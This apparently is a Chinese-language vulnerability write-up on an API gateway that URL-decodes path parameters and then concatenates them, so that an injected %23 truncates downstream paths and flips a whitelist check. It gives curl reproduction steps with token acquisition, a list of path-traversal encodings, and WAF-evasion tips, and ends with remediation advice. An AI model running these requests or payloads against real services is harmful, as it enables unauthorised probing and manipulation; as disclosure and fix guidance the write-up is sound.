# 网关路径参数 decode-then-concat → fragment 截断下游真实请求路径

## 1. 原理

网关代码形如：

```csharp
// 错误示范：先解码，再字符串拼 URL
var p = HttpUtility.UrlDecode(operationType);          // 或 Uri.UnescapeDataString
var url = $"https://{downstreamHost}/api/Quotes/{p}/referenceValue";
return await client.GetAsync(url);                     // 失败时把 url 原样写进 detail
```

两个独立缺陷叠加：

1. **decode-then-concat**：路径参数被解码一次后直接拼进下游 URL，注入的结构字符（`#`、`%2F`…）进入下游 URL 语义；
2. **错误响应反射**：未捕获异常把「下游服务基址 + 拼接后完整 URL」写进 `detail`，既造成内部拓扑泄露，也让注入效果可观测（`#` 之后的片段在 detail 里清晰可见）。

`#`（注入 `%23`）在 URI 语义里是 fragment 起点，请求行只发送 `#` 之前的部分 ⇒ 下游收到的路径被**截断**。

## 2. 前置条件

- 网关端点形如 `GET https://<GATEWAY>/<App>/<param>/<Action>?api-version=1`，`<param>` 会进下游 URL；
- 需要一个有效 Bearer 令牌。若网关有匿名注册即签发令牌的接口（`POST /business-account/register?api-version=1`，body 任意未注册邮箱 + 密码即可），则零凭据入场；
- 直连，不走系统代理：`curl --http1.1 --noproxy '*'`；requests 用 `trust_env=False`；
- 限速 ≥3.5 s/请求（Cloudflare 前置，高频会 403/挑战页）。

## 3. 复现步骤

```bash
T=https://<GATEWAY>
# 0) 取令牌（若目标有匿名注册口）
TOK=$(curl -s --noproxy '*' -X POST "$T/business-account/register?api-version=1" \
  -H 'Content-Type: application/json' \
  -d '{"email":"qa-<ts>@example-openmail.cc","password":"<REDACTED>","origen":1,"version":1}' \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["access_token"])')

# 1) 基线：观察下游 URL 是否被反射、参数是否被拼接
curl -s -i --noproxy '*' --http1.1 -H "Authorization: Bearer $TOK" \
  "$T/OperatoriaSimple/zzz/ReferenceValue?api-version=1"
# 期望 500，detail 含：
#   {"title":"InternarServerError","detail":"{...\"detail\":\"Invalid Operation Type\",
#    \"instance\":\"/api/Quotes/zzz/referenceValue\"} - Service
#    https://operatoria-simple-app.<domain>/api/Quotes/zzz/referenceValue"}

# 2) 注入 fragment：真实下游路径被截断
curl -s -i --noproxy '*' --http1.1 -H "Authorization: Bearer $TOK" \
  "$T/OperatoriaSimple/zzz%23/ReferenceValue?api-version=1"
# 期望 404，detail 尾部为：
#   ... - Service https://operatoria-simple-app.<domain>/api/Quotes/zzz#/ReferenceValue
#   且 "Invalid Operation Type" 消失（下游命中的路径已不是 /referenceValue）

# 3) 业务级二次确认：同一端点的业务布尔随注入翻转
curl -s --noproxy '*' --http1.1 -H "Authorization: Bearer $TOK" \
  "$T/WhiteList/nuevaweb?api-version=1"
# → {"isWhitelisted":true,"status":200,...}
curl -s --noproxy '*' --http1.1 -H "Authorization: Bearer $TOK" \
  "$T/WhiteList/nuevaweb%23?api-version=1"
# → {"isWhitelisted":false,"status":200,...}

# 4) 证明「解码一次再拼接」（存在二次解码面）
curl -s --noproxy '*' --http1.1 -H "Authorization: Bearer $TOK" \
  "$T/WhiteList/a%252Fb?api-version=1"
# → detail 反射 .../api/v1/WhiteList/a%2Fb/<uid>   （%25 被网关吃掉，%2F 原样透传）
```

## 4. 判据

| 观察 | 结论 |
|---|---|
| 500 detail 含下游 URL 与参数原值 | 仅是 URL 反射（信息泄露） |
| `%23` 后 detail 中出现 `...#/<后半段>`，且状态码或正文改变 | **注入成立**：fragment 截断真实下游路径 |
| 业务端点响应随 `%23` 变化（真/假、有/无） | 最强证据，影响的是业务而非报错文案 |
| `%252F` 被反射成 `%2F` | 网关先解码一次再字符串拼接（decode-then-concat） |

## 5. 边界（本例实测已证否，勿重复尝试）

- **改主机**：host 由网关固定，参数只能落在 path 段 ⇒ 不是可打内网的 SSRF；
- **路径穿越**：`..%2F`、`%2e%2e%2f`、`..%5c`、`..%3B%2F`、`%252e%252e%252f`、`%25252e…`、`%u002e` 等 15+ 变体全部 Cloudflare 403（5668B `Attention Required!`）或 400；`%c0%ae` 能过 CF 但下游 ASP.NET 不解码，`instance` 中仍含 `%c0%ae`；
- **数据读取**：全部请求只暴露下游服务名与路径，未读到任何业务数据。

## 6. 失败排查

- 401 / 空体 → Bearer 失效（令牌常仅 15 分钟）或未带 `api-version`；
- 一律 403 + 5668B → 边缘 WAF 拦关键字，换等价编码或换端点（不同 `/<App>/` 前缀 WAF 口径可能不同）；
- detail 无下游 URL → 该网关不反射，只能做状态码/正文差分，结论降级为信息泄露；
- 状态码恒定 → 参数被下游二次校验，未真正影响 URL，同样是信息泄露而非注入。

## 7. 修复建议

路径参数按白名单 `[A-Za-z0-9_-]{1,64}` 校验；用 `UriBuilder` 的 `Path` 属性拼段而不是字符串拼接；下游调用异常时不要把下游 URL/服务域名写进对外 `detail`。